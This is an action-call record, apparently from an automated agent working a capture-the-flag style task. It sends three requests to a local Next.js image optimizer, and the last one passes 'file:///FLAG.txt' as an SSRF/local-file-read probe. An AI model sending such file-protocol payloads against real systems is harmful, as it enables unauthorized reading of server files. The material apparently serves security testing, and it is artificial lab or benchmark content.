# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"img_opt_local","params":{"method":"GET","query":{"q":"75","url":"/api/s3/front_image_1.jpeg","w":"64"},"url":"http://127.0.0.1:32995/_next/image"},"reason":"测试 Next 图片优化器是否启用","tool_name":"do_http_request"},{"identifier":"img_opt_abs","params":{"method":"GET","query":{"q":"75","url":"http://127.0.0.1:32995/api/s3/front_image_1.jpeg","w":"64"},"url":"http://127.0.0.1:32995/_next/image"},"reason":"测试图片优化器远程 URL","tool_name":"do_http_request"},{"identifier":"img_opt_file","params":{"method":"GET","query":{"q":"75","url":"file:///FLAG.txt","w":"64"},"url":"http://127.0.0.1:32995/_next/image"},"reason":"测试图片优化器 file 协议（SSRF/LFI）","tool_name":"do_http_request"}],"identifier":"next_image_probe"}
```

